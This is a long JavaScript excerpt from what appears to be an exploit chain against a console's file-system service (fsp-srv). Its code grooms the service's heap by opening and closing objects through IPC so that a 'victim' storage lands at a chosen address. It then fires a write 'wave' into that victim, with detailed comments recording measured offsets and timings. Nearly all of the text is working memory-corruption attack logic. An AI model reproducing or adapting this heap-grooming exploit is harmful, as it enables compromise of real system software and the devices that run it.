            note("PIPELINE: solver wave unavailable (" + armed.stage +
                ": " + armed.detail + ")");
        }

        /*
         * A miss here is a measured outcome, not an error: the victim stays null and the wave's
         * own gate skips the shot. The placement's arrays flow into the shared cleanup either way.
         */
        if (EARLY_VICTIM) {
            /* EXP-POP-01's arenas: opened here, before the hold, so the class-51 carve that
             * follows page P is the next allocation in that free run. The cleanup closes
             * whatever this creates, used or not. */
            if (DISPOSABLE_WINDOW) {
                windowArenas = createWindowArenas(packet, WINDOW_ARENA_COUNT);

                if (windowArenas.length < WINDOW_ARENA_COUNT) {
                    note("PIPELINE: only " + windowArenas.length + " of " + WINDOW_ARENA_COUNT +
                        " window arenas opened, the window keeps the main arena");
                }
            }

            const early = await runEarlyVictimPlacement({readerSession, packet, arena, step,
                windowArenas, population});

            synchronizer = early.synchronizer;
            single = early.single;
            children = early.children;
            fine = early.fine;
            hold = early.hold;

            for (const earlyLight of early.mixLights) {
                mixLights.push(earlyLight);
            }

            if (early.victim) {
                targets.push(early.victim);
                victim = early.victim;
                readbackVictims = [early.victim, ...early.readbackCandidates];
                await log("Victim placed: the early chain recycled chunk 0 at P+0x1000 (" + early.detail + ")");
            }

            targeted = early.last;
            last = early.last;

            if (!early.ok) {
                earlyFailed = true;
                note("PIPELINE: the early chain failed (" + early.stage + ": " + early.detail +
                    "), the wave is skipped");
            }
        }

        /*
         * The pricing loop is gone. It opened and closed eight objects of the target class, and
         * those eight are exactly the free chunks the ten targets kept reusing -- measured as
         * 0x1b20 ten times over, never a page among them. Pricing is measured in place now, on the
         * allocations themselves, so nothing has to be opened just to be thrown away.
         */

        if (!EARLY_VICTIM) {

            /*
             * Conditioning: forty lights on the arena root. They share the span class -- the
             * step's point -- so they consume the remainder of a partial class-51 span the same
             * way the eight storages did, one chunk each at 13.5 ms instead of four chunks at
             * ~310 ms. The storm has two fewer seconds of pipeline to refill.
             */
            for (let index = 0; index < ORDER.light; index++) {
                const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

                if (!opened.ok) {
                    note("PIPELINE: light " + index + " failed (result=" + hex(opened.result) + ")");
                    break;
                }

                light.push(opened.object);
            }

            if (light.length !== ORDER.light) {
                note("PIPELINE: conditioning failed (light=" + light.length + ")");
                light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
                return;
            }

            const conditioned = sampleFree(readerSession, packet);

            await step("Conditioning the span class", conditioned, "lights=" + light.length);
            last = conditioned;

            if (INVENTORY_PROBE) {
                probeSpanInventory("after-conditioning", readerSession, packet, arena,
                                   INVENTORY_PROBE_STEP_CAP);
            }

            /*
             * One exchange, the fork's phase lever on our emitter: the last conditioning light
             * closes, its chunk goes back to the head of the span class's free list.
             */
            closeDomainObjectNow(arena.session, light.pop(), packet);

            const exchanged = sampleFree(readerSession, packet);

            await step("Exchanging the last light", exchanged);
            last = exchanged;

            /*
             * Population: eight 0xD0 groups and eleven class-2 parking pages. Each group's
             * fifty-nine opens run in one native frame (ALLOC-40's lever): the serial version's
             * 5.2 s was the biggest single window the resistant thread deposits its stock
             * through, and the frames cut it to a fraction of a second.
             */
            const groupScheduling = borrowThreadScheduling();
            const groupWorking = allocPage(PACKET_BYTES);
            const groupTemplates = allocPage(PACKET_BYTES);
            const groupResults = allocPage(PACKET_BYTES);
            const groupWait = allocPage(0x100);

            if (groupScheduling &&
                (!groupWorking || !groupTemplates || !groupResults || !groupWait)) {
                note("PIPELINE: the group frames could not allocate their buffers");
                light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
                return;
            }

            /*
             * The eight frames launch together first: their sends overlap inside fsp-srv or the
             * server serializes them, and the wall time says which. Any failure declines -- the
             * serial-frame loop below takes over, so a server-side concurrency cap cannot waste
             * the run.
             */
            let openedParallel = false;

            if (groupScheduling) {
                const parallel = await openReservationGroupsNative(readerSession, packet,
                                                                   ORDER.groupObjects,
                                                                   ORDER.groups, groupScheduling);

                if (parallel.ok) {
                    for (const group of parallel.groups) {
                        groups.push(group);
                    }

                    openedParallel = true;
                } else {
                    note("PIPELINE: the parallel group frames declined (" + parallel.error +
                        "), the serial frames take over");
                }
            }

            if (!openedParallel) {
                for (let index = 0; index < ORDER.groups; index++) {
                    let group;

                    if (groupScheduling) {
                        group = await openReservationGroupNative(readerSession, packet, ORDER.groupObjects,
                                                                 groupScheduling, groupWorking,
                                                                 groupTemplates, groupResults, groupWait);
                    } else {
                        group = openReservationGroup(readerSession, packet, ORDER.groupObjects);
                    }

                    if (!group.ok) {
                        note("PIPELINE: group " + index + " failed (" + group.error + ")");
                        groups.forEach(item => closeReservationGroup(item, true, packet));
                        light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
                        return;
                    }

                    groups.push(group);
                }
            }

            const population = sampleFree(readerSession, packet);

            await step("Populating the 0xD0 groups", population, "groups=" + groups.length +
                " objects=" + groups.length * ORDER.groupObjects +
                " mode=" + (openedParallel ? "frames-parallel" :
                (groupScheduling ? "frames" : "serial")));
            last = population;

            if (INVENTORY_PROBE) {
                probeSpanInventory("after-groups", readerSession, packet, arena,
                                   INVENTORY_PROBE_STEP_CAP);
            }

            for (let index = 0; index < ORDER.parkingPages; index++) {
                const page = openBurst(arena, packet, PAGE_OBJECTS);

                if (!page.ok) {
                    note("PIPELINE: parking page " + index + " failed (" + page.detail + ")");
                    parking.forEach(item => releaseBurst(item, packet));
                    groups.forEach(item => closeReservationGroup(item, true, packet));
                    light.forEach(object => closeDomainObjectNow(arena.session, object, packet));
                    return;
                }

                parking.push(page);
            }

            const parked = sampleFree(readerSession, packet);

            await step("Parking the class-2 pages", parked, "pages=" + parking.length);
            last = parked;

            /* 3. The hole: one uninterrupted burst, released at once, then a 33-object edge. */
            const hole = openBurst(arena, packet, ORDER.holePages * PAGE_OBJECTS + ORDER.holeTail);

            if (!hole.ok) {
                note("PIPELINE: hole burst failed (" + hole.detail + ")");
                return;
            }

            const holeHeld = sampleFree(readerSession, packet);

            await step("Holding the hole burst", holeHeld, "objects=" + hole.objects.length);
            last = holeHeld;

            releaseBurst(hole, packet);

            const holeReleased = sampleFree(readerSession, packet);

            await step("Releasing the hole", holeReleased);

            if (INVENTORY_PROBE) {
                probeSpanInventory("after-hole-release", readerSession, packet, arena,
                                   INVENTORY_PROBE_HOLE_CAP);
            }

            last = holeReleased;

            edge = openBurst(arena, packet, ORDER.holeTail);

            if (!edge.ok) {
                note("PIPELINE: hole edge failed (" + edge.detail + ")");
                return;
            }

            const edged = sampleFree(readerSession, packet);

            await step("Holding the hole's edge", edged, "objects=" + edge.objects.length);
            last = edged;

            /*
             * The hold. Everything above the pages we mean to keep is consumed and kept alive, so
             * that when the synchronizer asks for P there is exactly one free extent left and P is
             * carved at its base. Everything the span will need sits directly above P, and no medium
             * block exists anywhere else for the allocator to prefer: it is the only block there is.
             *
             * cmd 2 is the lever for this, not the class-2 burst. It costs 0x1B48 (1.7 pages) per
             * object and a session holds 499 of them, which is 851 pages -- the whole heap. The
             * class-2 burst caps at 14307 objects, 112 pages, so it can never do this job.
             */
            /*
             * Only the span's own pages are kept. The commit does not need page cache here: its 1 MiB
             * of blocks is allocated when the file is created, in the ordinary phase, and the 56
             * in-wave writes only touch blocks that already exist -- they measured 0x7C0, not 256
             * pages. Keeping less is what lets the hold reach the cmd 2 cap, which is the saturation
             * the reference gets from its 35 heavy storages.
             */
            const holdKeepBytes = (1 + plan.spanPages + GROOM_TAIL_PAGES) * EXPECTED_PAGE_BYTES;
            const holdResult = await holdBelowKeep({arena, readerSession, packet,
                keepBytes: holdKeepBytes, slotsLeft: BULK_OBJECT_LIMIT, label: "Holding below the keep"});

            hold = holdResult.hold;
            fine = holdResult.fine;

            if (!holdResult.ok) {
                note("FATAL: " + holdResult.detail + "; the groom would starve the wave.");

                return;
            }

            await step("Holding below the keep", holdResult.held, "bulk=" + hold.length + "/" + holdResult.bulk +
                " fine=" + (fine?.ok ? fine.objects.length : 0) + "/" + holdResult.fineObjects +
                " keep=" + hex(holdKeepBytes));
            last = holdResult.held;

            /*
             * The conditioning storages stay open. Closing them is what hands the target class its
             * free chunks back: eight of them plus the four from the calibration are exactly the dozen
             * the ten targets happily reuse, measured as 0x1b20 every time. Kept alive, their chunks
             * are occupied, so the targets have to carve pages from the frontier -- which is the whole
             * condition for the span to sit where the aim expects it.
             */
            /*
             * Page P. The synchronizer opens one page of objects, keeps the slot at index 127 and
             * retires its neighbours, so the permanent sits in the first fresh page whatever the
             * prior-hole phase was.
             */
            /*
             * P's page opens on the arena, the span's pages on a session of their own. The permanent
             * holds the first page; everything else on the arena retires, which leaves P full once the
             * children arrive, and the span's pages stay held until their release above it.
             */
            const synchronizerObjects = PAGE_OBJECTS * (1 + plan.spanPages);

            note("Opening the synchronizer burst: objects=" + synchronizerObjects +
                " pages=" + (1 + plan.spanPages) + " permanent=" + ORDER.synchronizerPermanent);

            /*
             * Two bursts, two sessions. P's page opens on the arena: its temporaries retire at
             * the page-P step, its permanent holds the page to the wave. The span's pages open on a session of
             * their own, because the fork's release is one CloseObject de groupe -- the owner's
             * handle -- and the session's teardown is what can hand the emptied pages back to the
             * central heap. Closing the objects one by one measurably does not: 3328 individual
             * closes returned one page out of twenty-six (back=0x1080, 2026-12-08).
             */
            synchronizer = openBurst(arena, packet, PAGE_OBJECTS);

            if (!synchronizer.ok) {
                note("PIPELINE: synchronizer failed (" + synchronizer.detail + ")");
                return;
            }

            const spanArena = createArena(packet);

            if (!spanArena) {
                note("PIPELINE: span session could not be opened");
                return;
            }

            const spanBurst = openBurst(spanArena, packet, PAGE_OBJECTS * plan.spanPages);

            if (!spanBurst.ok) {
                note("PIPELINE: span burst failed (" + spanBurst.detail + ")");
                closeHandle(spanArena.session);
                return;
            }

            const synchronizerHeld = sampleFree(readerSession, packet);

            await step("Carving P and the span pages", synchronizerHeld,
                       "objects=" + synchronizer.objects.length);
            last = synchronizerHeld;

            /*
             * Only P's own temporaries retire here. The span's pages above P -- every object the
             * burst opened past its first page -- stay held until the span release, right before the mix: a
             * page the aim needs carvable is never left free and hoped for, it is held and released
             * at the moment the only legitimate client is in flight. The freed run then sits at the
             * free list's head, the freshest thing the allocator can serve, and the span's carve
             * takes P + 0x1000 the same way the guards' chunks take P after the wave's release:
             * by freshness, not by best-fit luck.
             */
            let retired = 0;

            for (let index = 0; index < PAGE_OBJECTS; index++) {
                if (index === ORDER.synchronizerPermanent) {
                    continue;
                }

                if (closeDomainObjectNow(synchronizer.session,
                                         synchronizer.objects[index], packet) === 0) {
                    retired++;
                }
            }

            const pageP = sampleFree(readerSession, packet);

            if (INVENTORY_PROBE) {
                probeSpanInventory("after-hold-sync", readerSession, packet, arena,
                                   INVENTORY_PROBE_STEP_CAP);
            }

            await step("Retiring page P's temporaries", pageP, "retired=" + retired + "/" + (PAGE_OBJECTS - 1) +
                " held=" + spanBurst.objects.length +
                " permanent=" + hex(synchronizer.objects[ORDER.synchronizerPermanent]));
            last = pageP;

            /*
             * 5c. Fill the page. The permanent sits in the first fresh page with 127 free slots
             * around it; these children are what make the page full, so no later class-2 allocation
             * can split it. A fill that costs more than 127 chunks means the children carved another
             * page, which is the synchronizer missing its target.
             */
            /* One allocation first: it says whether the 127 free slots of the permanent's page are
             * still reachable, before the fill of 127 hides the answer inside a page charge. */
            single = openBurst(arena, packet, 1);

            if (!single.ok) {
                note("PIPELINE: probing page P's slots failed (" + single.detail + ")");
            }

            const singleRead = sampleFree(readerSession, packet);

            await step("Probing page P's free slots", singleRead, "cost=" +
                (pageP.ok && singleRead.ok ? hex(pageP.free - singleRead.free) : "?"));

            children = openPageChildren(arena.session, arena.root, packet,
                                        ORDER.synchronizerFill);

            if (!children.ok) {
                note("PIPELINE: page fill failed (" + children.detail + ")");
                return;
            }

            const filled = sampleFree(readerSession, packet);
            const fillBytes = filled.ok && singleRead.ok ? singleRead.free - filled.free : null;
            const fillExpected = ORDER.synchronizerFill * 0x20;

            if (INVENTORY_PROBE) {
                probeSpanInventory("after-page-P", readerSession, packet, arena,
                                   INVENTORY_PROBE_STEP_CAP);
            }

            await step("Filling page P", filled, "children=" + children.objects.length +
                " expected=" + hex(fillExpected) +
                (fillBytes === null ? "" : fillBytes === fillExpected ? " exact" : " MISMATCH"));
            last = filled;

            /*
             * Parking release: seven class-2 chunks go back right before the span
             * opens, no earlier. It is not about freeing memory, it is about the shape of the class-2
             * arena at the moment the span asks for room.
             */
            const gaveBack = [];

            for (let index = 0; index < TARGET_PARKING_RELEASE; index++) {
                const page = parking[parking.length - 1];

                if (!page || page.objects.length === 0) {
                    break;
                }

                const object = page.objects.pop();

                if (closeDomainObjectNow(page.session, object, packet) === 0) {
                    gaveBack.push(object);
                }
            }

            const unparked = sampleFree(readerSession, packet);

            await step("Releasing the target parking", unparked, "chunks=" + gaveBack.length + "/" +
                TARGET_PARKING_RELEASE);
            last = unparked;

            if (INVENTORY_PROBE) {
                probeSpanInventory("after-parking-release", readerSession, packet, arena,
                                   INVENTORY_PROBE_STEP_CAP);
            }

            /*
             * The late phase mix and the victim. The slab spawn takes P for the path class; then
             * the mix crosses the span class's boundary while the hole is the only free run below
             * the wave's slack, and the storage that follows the crossing is the victim at P + 0x1000,
             * by construction. The fork's target-saturation phase did the same crossing with 4
             * lights and 35 heavies held across the placement (so1anum stage2-target-saturation.cjs):
             * the mix consumes the class's current-span remainder so the next allocation forces a
             * fresh span, and the fresh span carves the hole because nothing else is free below it.
             * Our heavies cap at ten a session, so the mix is lights -- they share the span class
             * and one session holds 499 of them. Nothing is released between the parking and this
             * point, as before: a chunk handed back is a chunk the class could serve instead.
             */
            const targets = [];
            const mixLights = [];

            /*
             * The pair that once produced a page carve in the guards' dose: fill the old slab with six
             * file opens, then one more path request that has to carve. Measured then as 0x1d20 (page
             * plus four chunks plus a transient) and 0x16c0 (page plus one rename). Both runs fired and
             * both read `original`, but their header carried no alias at all, so that verdict said
             * nothing about the geometry. Now it does.
             */
            const slabFill = [];
            const slabHandles = [];

            for (const path of wave ? wave.waveFillPaths : []) {
                const handle = ipcOpenFile(wave.commitHandle, path, 2);

                if (handle) {
                    slabFill.push(path);
                    slabHandles.push(handle);
                }
            }

            const slabSource = allocPage(PATH_BYTES + 0x100);
            const slabSpawned = slabSource ? spawnPathSlab(packet, slabSource) : "no-buffer";
            const slabSample = sampleFree(readerSession, packet);

            /*
             * The wave opens the same six files again for the real fill, and a write open on a file
             * this session already holds is refused. The page carve the spawn just measured is all
             * the mix is for, so the handles go back once the sample is taken.
             */
            slabHandles.forEach(handle => closeHandle(handle));

            note("Spawning the path slab: fill=" + slabFill.length + "/" + (wave ? wave.waveFillPaths.length : 0) +
                " spawn=" + slabSpawned +
                " free=" + hex(slabSample.ok ? slabSample.free : 0));



            /*
             * The late drain, the only one the wave will see. The coarse batches eat the bulk at
             * the transport's rate -- sixty-four opens per native frame, one sample per batch -- and
             * the fine phase that follows hunts the boundary at the exact per-light granularity.
             * Both phases' lights join the same held list, and the anchor, opened the instant the
             * boundary is found, joins them too: it holds the boundary's slab alive through the
             * recycle.
             */
            if (INVENTORY_PROBE) {
                probeSpanInventory("before-mix", readerSession, packet, arena,
                                   INVENTORY_PROBE_MIX_CAP);
            }

            const coarseScheduling = borrowThreadScheduling();
            const coarse = coarseScheduling ?
                await coarseDrainLights(arena, readerSession, packet, coarseScheduling,
                                        MIX_FINE_FLOOR_BYTES) : null;
            const coarseEntries = coarse ? coarse.entries : [];

            for (const light of coarseEntries) {
                mixLights.push(light);
            }

            const mixed = saturateSpanClass(readerSession, packet, arena, "Crossing the span boundary",
                                            MIX_FINE_FLOOR_BYTES, MIX_FINE_MAX_LIGHTS,
                                            !EARLY_RETURN_RECARVE);

            for (const light of mixed.entries) {
                mixLights.push(light);
            }

            if (mixed.anchor) {
                mixLights.push(mixed.anchor);
            }

            /*
             * The span release, after the crossing this time. The mix's inventory is this
             * release: the 27 pages come back as ~9 fresh slabs, ~72 span chunks the mix would
             * otherwise re-open one by one, the invariant ~99 of every frozen run at keep 292
             * (2026-12-09, logs 210238/210450 side by side: entry 49 and 52, window and none,
             * the same floor-stopped 99). Freed here instead, they become the buddy's freshest
             * run, and under the freeze the victim is that run's first legitimate carver:
             * nothing else runs to take its head. The victim's span carves the released run's
             * head, which places it at P + 0x1000 by freshness -- the guards-and-trigger law of
             * P, one level up.
             *
             * One handle close does the whole release: the span session's teardown destroys its
             * 3328 objects and their pages in a single pass, the fork's CloseObject de groupe.
             * The individual closes measurably do not return the pages (back=0x1080 against
             * ~0x1A000 held, 2026-12-08); the teardown is the last untested path. The wake single
             * and the settle give the accounting a moment after it, and the back reading says
             * whether the pages reached the central heap.
             */
            const beforeSpanRelease = sampleFree(readerSession, packet);

            /*
             * The teardown frees the memory asynchronously: the counter read 0x1080 of ~0x1A000
             * within a 5 ms settle (2026-12-08) while the cleanup's full recovery, seconds later,
             * proved everything had been released -- the session close itself works, and its
             * return value means something else than the svc result. Poll for the return instead
             * of trusting one settle: the victim's span is funded by these pages coming back,
             * and its open must land after they are central, or it carves the general region
             * instead.
             */
            const spanCloseReturn = Number(closeHandle(spanArena.session)) >>> 0;
            const wakeSingle = openBurst(arena, packet, 1);

            let spanBack = null;
            let spanPolls = 0;
            let spanReleased = sampleFree(readerSession, packet);

            for (let poll = 0; poll < 8; poll++) {
                await waitMs(10);
                spanPolls++;

                spanReleased = sampleFree(readerSession, packet);
                const back = beforeSpanRelease.ok && spanReleased.ok ?
                    spanReleased.free - beforeSpanRelease.free : null;

                if (spanBack !== null && back === spanBack) {
                    break;
                }

                spanBack = back;
            }

            await step("Releasing the span's pages", spanReleased,
                       "session=0x" + spanCloseReturn.toString(16) +
                " wake=" + (wakeSingle.ok ? "open" : "failed") +
                " polls=" + spanPolls +
                (spanBack === null ? "" : " back=" + hex(spanBack)));
            last = spanReleased;

            /*
             * The fill, now that the run exists. The mix's boundary is only the witness
             * that the arena was empty: its slab carved above the span burst, pages too high,
             * and recycling it would place the victim there while the aim writes at the
             * released run's head (PLACE-19, confirmed by the frozen run of 2026-12-09: alive
             * victim, healthy wave, original readback nine times over). The fill reopens
             * against the released run instead: its first front carves the run's head -- the
             * freshest block the buddy holds -- so the front light takes chunk 0 at P + 0x1000,
             * and the recycle below hands that chunk to the victim's array.
             */
            const fill = saturateSpanClass(readerSession, packet, arena, "Filling against the released run",
                                           MIX_FINE_FLOOR_BYTES, FILL_MAX_LIGHTS,
                                           !EARLY_RETURN_RECARVE);

            for (const light of fill.entries) {
                mixLights.push(light);
            }

            if (!fill.boundary) {
                note("Filling against the released run: ended without a front (" + fill.entries.length + " lights" +
                    (fill.entries.length === FILL_MAX_LIGHTS ? ", the cap" : "") +
                    "), victim=none");
            }

            /* The witness boundary stays held: its chunk was never the placement. */
            if (mixed.boundary) {
                mixLights.push(mixed.boundary);
            }

            /*
             * The victim, by recycle of the FILL's front chunk: nameVictim closes it, the
             * fill's anchor keeps the fresh slab alive, and the heavy's open takes chunk 0
             * back -- the victim's array lands exactly where the aim writes. A failed recycle
             * leaves the fill's boundary open, so it joins the held list instead of leaking.
             */
            const named = fill.boundary ? await nameVictim(readerSession, packet, arena, fill.boundary) : null;
            victim = named && named.ok ? named.entry : null;

            if (named && named.ok) {
                // the fill's boundary was closed by the recycle
            } else if (fill.boundary) {
                mixLights.push(fill.boundary);
            }

            if (victim) {
                targets.push(victim);
            }

            targeted = sampleFree(readerSession, packet);

            const drainSummary = "lights=" + mixLights.length +
                " crossing=" + (mixed.boundary ? "yes" : "none") +
                " victim=" + (victim ? "open" : "none");

            await step("Placing the victim", targeted, drainSummary);
            last = targeted;
        }

        /*
         * The pin. One page of class-2 anchors has to cost exactly one page: cheaper means the
         * slab already had a page's worth of free slots, dearer means the burst carved more
         * than one. Either way the reservation is not the single full page the aim assumes,
         * and the settled bracket says so without needing a hit.
         *
         * The fork's step is the same object: pinReservationOwner opens 128 objects on cmd 400
         * and checks the delta for 0x1000. Its page is not the one the wave releases -- that
         * page is built by installReservationReleaseRequests from the reservation's own 128
         * objects. So the fork's pin also holds a second page, and here, where P is built
         * earlier by the synchronizer, the reading is the whole of the anchors' contribution
         * (PLACE-28).
         */
        if (!earlyFailed) {
            const pinned = await settleBracket(readerSession, packet,
                                               () => openBurst(arena, packet, PAGE_OBJECTS));
            pin = pinned.result;

            await step("Pinning the class-2 page", settledSample(pinned.after),
                       "anchors=" + (pin.ok ? pin.objects.length : 0) +
                       " settled=" + describeSettledPage(pinned.bytes) +
                       " [" + describeSettle(pinned.before) + " -> " +
                       describeSettle(pinned.after) + "]");

            last = settledSample(pinned.after);
        }

        /*
         * The block release and the wave. Closing the 128 chunks returns nothing by
         * itself, because the slab keeps its pages; the block comes back on the next allocation.
         * The wave does the release in band, lets the kick return the page, then starts the guard
         * renames on the hole that leaves.
         */
        if (children && synchronizer) {
            pageBlock = children.objects.slice();

            pageBlock.push(synchronizer.objects[ORDER.synchronizerPermanent]);
        }

        /*
         * The readback set is the victim and the storages that filled its span. The fork reads
         * every target of the span and calls the one whose alias flipped the owner; the same
         * census here names the chunk the aim reached instead of betting on the victim alone.
         * The control is shared, since all of them are the same content storage.
         */
        if (wave) {
            wave.readbackVictims = readbackVictims.length > 0
                ? readbackVictims
                : (victim ? [victim] : []);
            wave.readbackDrains = mixLights.length;
        }

        /*
         * Without a victim the wave is pointless: the aim would write into free space and every
         * attempt would read "original" whatever f does. The same skip fires when the drain loop
         * ate the wave's working room, because a starved sweep crashes the service instead of
         * measuring anything.
         */
        if (victim && targeted.ok && targeted.free >= WAVE_FREE_FLOOR_BYTES + WAVE_LAUNCH_MARGIN_BYTES) {
            fired = await runPlacementWave({readerSession, packet, arena, block: pageBlock,
                prepared: wave});
        } else {
            if (victim) {
                note("PIPELINE: free=" + hex(targeted.ok ? targeted.free : 0) +
                    " is under the wave floor " + hex(WAVE_FREE_FLOOR_BYTES + WAVE_LAUNCH_MARGIN_BYTES) +
                    " (floor " + hex(WAVE_FREE_FLOOR_BYTES) + " + launch margin " +
                    hex(WAVE_LAUNCH_MARGIN_BYTES) + "), the wave is skipped");
            } else {
                let skipReason;

                if (EARLY_VICTIM) {
                    skipReason = "the early window produced no victim, the aim would hit dead space";
                } else {
                    skipReason = "no front span was carved, the aim would hit dead space";
                }

                note("PIPELINE: " + skipReason + ", the wave is skipped");
            }

            fired = {last, kick: {ok: false, objects: []}};
        }

        last = fired.last;

        /*
         * The explicit resume: the wave's readback is the last step that needs the game
         * frozen. The cleanup's closes below run on the live game, and the reconciliation
         * after the finally needs it outright ("recovery needs the game to run"). The
         * finally keeps the guard for any exit that skips this point.
         */
        if (PAUSE_GAME_THREADS && pausedGame && pausedGame.paused.length > 0) {
            const resumed = resumeGameThreads(pausedGame);
            resumedGame = true;
            note("Resuming the game: threads=" + pausedGame.paused.length +
                " failures=" + resumed.failures.length);
        }

        let permanentText;

        if (synchronizer) {
            permanentText = hex(synchronizer.objects[ORDER.synchronizerPermanent]);
        } else {
            permanentText = "none";
        }

        note("Summarizing the run: entry=" + hex(last.free) +
            " targets=" + targets.length + " permanent=" + permanentText);

        /*
         * The arena's domain table goes back in one IPC. Closing its objects one by one measured
         * ~0.3 ms each for the ~2700 a run holds (~0.8 s), and ALLOC-11 measured that those
         * closes return nothing to the heap: the owner's close is what releases the pages. The
         * closeHandle below is therefore the release, not an afterthought. The reservation
         * groups own their own sessions and still close object by object.
         */
        groups.forEach(item => closeReservationGroup(item, true, packet));

        if (wave) {
            /* A guard or drainer never cloned at wave time still carries its handle = 1
             * placeholder, and handle 1 belongs to whoever owns it: closing a stranger's handle
             * would free a live object. Only real clones pass. */
            wave.guards.forEach(guard => {
                if (guard.handle > 1) {
                    closeHandle(guard.handle);
                }
            });
            wave.drainers.forEach(drainer => {
                if (drainer.handle > 1) {
                    closeHandle(drainer.handle);
                }
            });

            if (wave.padHandle) {
                closeHandle(wave.padHandle);
                wave.padHandle = 0;
            }

            closeHandle(wave.triggerHandle);
            closeHandle(wave.candidate);

            if (wave.commitFile) {
                closeHandle(wave.commitFile);
                wave.commitFile = 0;
            }

            if (wave.commitHandle) {
                ipcDeleteDirectoryRecursively(wave.commitHandle, WAVE_DIR);
                ipcCommit(wave.commitHandle);
                closeHandle(wave.commitHandle);
            }
        }

        windowArenas.forEach(window => closeHandle(window.session));
        population.forEach(item => closeHandle(item.session));
        closeHandle(arena.session);
        await waitMs(SETTLE_MS);
    } finally {
        if (PAUSE_GAME_THREADS && pausedGame && !resumedGame && pausedGame.paused.length > 0) {
            const resumed = resumeGameThreads(pausedGame);
            resumedGame = true;
            note("Resuming the game (finally guard): threads=" + pausedGame.paused.length +
                " failures=" + resumed.failures.length);
        }
    }


    /*
     * Compared to a floor, not to the exact entry value: a few pages stay missing after every
     * run, the counter jitters by 0x50, and demanding equality made the log cry wolf while the
     * heap was in the state a next run can start from.
     */
    const recovered = await reconcileHeap(readerSession, packet,
                                          Math.max(ENTRY_FREE_MIN, sampleEntry - RECOVERY_SLACK));

    await log("Recovering the heap: free=" + hex(recovered.free) +
        " entry=" + hex(sampleEntry) +
        " recovered=" + (recovered.ok ? "yes/" + recovered.attempts : "no/" + recovered.attempts) +
        " curve=" + curveText(recovered) +
        " drift=" + (recovered.ok ? hex(recovered.free - sampleEntry) : "?"));
}
